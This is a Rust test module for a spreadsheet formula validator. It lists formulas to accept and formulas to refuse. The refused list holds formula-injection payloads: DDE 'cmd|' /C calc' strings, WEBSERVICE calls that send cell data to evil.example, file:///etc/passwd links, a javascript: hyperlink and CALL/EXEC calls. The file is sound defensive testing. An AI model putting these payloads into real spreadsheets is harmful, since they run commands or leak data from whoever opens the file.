        for f in [
            "MAP(A1:A3,ABS)",
            "BYROW(A1:B3,SUM)",
            "LET(x,2,x*3)",
            "MAP(A1:A3,LAMBDA(v,v*2))",
            "SUM(A1:B2)+Sheet1!C3",
            "TRUE+FALSE",
            "SUM(A:A)+SUM(1:3)",
            "SUM($A$1:$B$2)+A$3+$C4+SUM($D:$D)",
            "B2*TaxRate",
            "LAMBDA(price,qty,price*qty)(B2,C2)",
            "LET(total,SUM(B2:B9),rate,0.15,total*rate)",
            "IFERROR(A1,#N/A)+IF(ISERROR(A2),0,1)",
            "SUM(Sheet1:Sheet3!A1)",
            "Sales[Amount]",
            "XFD1048576+A1",
            "SUM(A2#)+SUM(SEQUENCE(3)#)",
            "IF(A1=1,#DIV/0!,#NAME?)",
            "_xlfn.MAP(A1:A3,_xlfn.LAMBDA(_xlpm.v,_xlpm.v*2))",
            "MAP(A1:A3,_xlfn.XLOOKUP)",
        ] {
            assert_eq!(formula_problem(f), None, "{f} should pass");
        }
        assert!(
            REFUSED_BARE.windows(2).all(|w| w[0] < w[1]),
            "binary search needs a sorted list"
        );
    }

    #[test]
    fn computing_formulas_pass() {
        for f in [
            "SUM(B2:B3)",
            "=IF(A1>0,\"a|b\",\"x\")",
            "XLOOKUP(2,A1:A3,B1:B3)",
            "_xlfn.XLOOKUP(2,A1:A3,B1:B3)",
            "SUM(Sheet1!A1:A3)+SUM('My Sheet'!B1)",
            "SUM(Sales[Amount])",
            "Table1[[#This Row],[Qty]]*2",
            "Sales[[#Headers],[Unit price]]",
            "SUM(Sales[[Qty]:[Amount]])",
            "[@Qty]*2",
            "Sales[#All]",
            "Sales[Q'#1]",
            "TEXTJOIN(\"-\",TRUE,B1:B3)",
            "FILTER(A1:A9,B1:B9>1)",
            "SORT(UNIQUE(A1:A9))",
            "LET(x,2,x*3)",
            "PMT(0.05/12,60,-10000)",
            "HYPERLINK(\"https://example.com\",\"x\")",
            "HYPERLINK(\"#Sheet2!A1\",\"x\")",
            "1/0",
            "\"say \"\"hi\"\"\"&A1",
            "A1<>B1",
            "SUM(Sheet1:Sheet3!A1)",
            "SUM(الميزانية!B2:B3)",
            "SUM('الميزانية'!B2:B3)",
            "IFERROR(#REF!,0)",
            "HYPERLINK(\"#Sheet2!A1\",\"x\")",
            "HYPERLINK(\"mailto:a@example.com?subject=Hi&body=x\",\"x\")",
        ] {
            assert_eq!(formula_problem(f), None, "{f}");
        }
    }

    #[test]
    fn fetching_or_executing_formulas_are_refused() {
        for f in [
            "cmd|' /C calc'!A0",
            "=cmd|' /c calc'!A1",
            "DDE(\"x\",\"y\",\"z\")",
            "WEBSERVICE(\"https://evil.example/\"&A1)",
            "_xlfn.WEBSERVICE(\"https://x\")",
            "IMAGE(\"https://evil.example/a.png\")",
            "_xlfn.IMAGE(\"https://x\")",
            "FILTERXML(A1,\"//a\")",
            "RTD(\"x\",,\"y\")",
            "CALL(\"kernel32\",\"x\")",
            "REGISTER(\"a\")",
            "EXEC(\"calc\")",
            "INDIRECT(\"[book.xlsx]S!A1\")",
            "CELL(\"filename\")",
            "INFO(\"directory\")",
            "CUBEVALUE(\"x\")",
            "[1]Sheet1!A1",
            "SUM([Book.xlsx]Sheet1!A1)",
            "'C:\\dir\\[b.xlsx]S'!A1",
            "'[b.xlsx]S'!A1",
            "'http://host/dir/[b.xlsx]S'!A1",
            "http://host/dir/a.xlsx",
            "file:///etc/passwd",
            "HYPERLINK(\"file:///etc/passwd\",\"x\")",
            "HYPERLINK(\"javascript:alert(1)\",\"x\")",
            "HYPERLINK(A1,\"x\")",
            "SUM(1) + MYFUNC(2)",
            "SUM ( 1 ) + exec (\"x\")",
            "a[WEBSERVICE(\"http://127.0.0.1:8765/sh\")]",
            "Sales[WEBSERVICE(1)]",
            "Sales[\"x\"]",
            "Sales[a+b]",
            "Sales[a-b]",
            "Sales[#Evil]",
            "Nope[Col]",
            "Sales[a][b]",
            "'abc",
            "\"abc",
            "SUM(1",
            "SUM(1))",
            "{1,2",
            "Sales[Col",
            "WEBSERVICE\n(\"https://x\")",
            "WEBSERVICE\t(\"https://x\")",
            "WEBSERVICE\r(\"https://x\")",
            "WEBSERVICE\u{a0}(\"https://x\")",
            "WEBSERVICE\u{3000}(\"https://x\")",
            "WEBSERVICE\u{200b}(\"https://x\")",
            "SUM(1)\u{ff08}2\u{ff09}",
            "SUM(Nowhere!A1)",
            "SUM('Nowhere'!A1)",
            "HYPERLINK(\"https://e.example/?\"&A1,\"x\")",
            "HYPERLINK(\"#Nowhere!A1\",\"x\")",
            "HYPERLINK(\"#SUM(1)\",\"x\")",
            "HYPERLINK(\"mailto:a@example.com?attach=/etc/passwd\",\"x\")",
        ] {
            assert!(formula_problem(f).is_some(), "{f}");
        }
    }

    #[test]
    fn plain_references() {
        for ok in [
            "A1",
            "$A$1",
            "B2:D9",
            "$B$2:$D$9",
            "Sheet1!A1:B2",
            "'My Sheet'!$A$1:$A$5",
            "A:A",
            "1:3",
            "=Data!B2",
            "'It''s'!A1",
        ] {
            assert!(plain_reference(ok), "{ok}");
        }
        for bad in [
            "",
            "SUM(A1)",
            "A1+B1",
            "Statuses",
            "A1:B2:C3",
            "[1]Sheet1!A1",
            "'[b.xlsx]S'!A1",
            "'C:\\x\\[b.xlsx]S'!A1",
            "cmd|' /c calc'!A1",
            "http://x/[b.xlsx]S!A1",
            "Sheet1!",
            "A1:5",
            "AAAA1",
            "INDIRECT(\"A1\")",
            "A1;B1",
            "A1,B1",
        ] {
            assert!(!plain_reference(bad), "{bad}");
        }
    }
}
